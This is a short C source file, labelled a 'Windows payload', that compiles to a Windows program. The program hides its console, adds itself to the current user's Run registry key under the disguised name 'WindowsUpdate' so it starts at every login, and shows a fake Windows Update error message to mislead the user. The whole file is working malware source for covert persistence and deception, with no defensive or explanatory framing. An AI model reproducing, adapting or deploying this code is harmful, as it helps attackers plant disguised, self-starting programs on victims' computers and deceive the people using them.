// Simple Windows payload - compiles with MinGW on Ubuntu
#include <windows.h>

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR cmd, int show) {
    // Hide console
    HWND hWnd = GetConsoleWindow();
    ShowWindow(hWnd, SW_HIDE);
    
    // Create persistence
    HKEY hKey;
    char exePath[MAX_PATH];
    GetModuleFileName(NULL, exePath, MAX_PATH);
    
    // Add to registry
    RegOpenKeyEx(HKEY_CURRENT_USER, 
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE, &hKey);
    RegSetValueEx(hKey, "WindowsUpdate", 0, REG_SZ, 
                 (BYTE*)exePath, strlen(exePath) + 1);
    RegCloseKey(hKey);
    
    // Show fake error to user
    MessageBox(NULL, 
        "Windows Update Error 0x80070002\n\nPlease restart your computer.",
        "Windows Update", MB_OK | MB_ICONERROR);
    
    return 0;
}